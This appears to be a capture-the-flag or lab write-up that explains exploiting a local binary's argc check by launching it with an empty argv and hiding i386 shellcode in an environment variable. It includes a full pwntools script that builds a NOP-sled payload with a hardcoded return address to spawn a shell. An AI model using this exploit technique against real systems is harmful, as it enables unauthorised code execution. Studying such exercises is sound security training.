## Description
So basically for this one, in ghidra we can see that the program checks explicitly that the argc == 1 and that the argc first byte is a null byte. So the trick for this is we use the fact that in linux, we can execute a program with an empty argv string. But then where do we put our shellcode? We can put it in the environment variables, which is passed to the program. Since it is the argument of main that comes after argv, it will be stored at a offset relative to it, which we can see in ghidra. 

Sure enough, if we pass a large enough payload in the environment variable, we can see the core_info dump contains our payload on the stack. We can use the stack address it prints out to get a correct value of our return address into the nopsled, and get our shell to cat the flag. 
## Exploit

```
#!/usr/bin/env python3

from pwn import *

context.update(arch='i386', os='linux')

shellcode = '''
    /* execve(path='/bin///sh', argv=['sh'], envp=0) */
    /* push '/bin///sh\x00' */
    push 0x68
    push 0x732f2f2f
    push 0x6e69622f
    mov ebx, esp
    /* push argument array ['sh\x00'] */
    /* push 'sh\x00\x00' */
    push 0x1010101
    xor dword ptr [esp], 0x1016972
    xor ecx, ecx
    push ecx /* null terminate */
    push 4
    pop ecx
    add ecx, esp
    push ecx /* 'sh\x00' */
    mov ecx, esp
    xor edx, edx
    /* call execve() */
    push 0x4b /* 0xb */
    pop eax
    xor eax, 0x40
    int 0x80
'''
payload = b'a'*20
payload += b'\x90'*(258-len(payload))
payload += p32(0xdeadbeef)
payload += p32(0xffffd8e8) #0xffffd3e5 0xffffdd18:
payload += b'\x90'*80
payload += asm(shellcode)
payload += b'A'*1000
print(f"[*] Payload (execve /bin/sh): ")
print(payload)

import os 
env = dict(os.environ)
env = {'A': payload}
p = process(executable='/home/lab03/argc0/target', argv=[b""], env=env)
p.interactive()
```
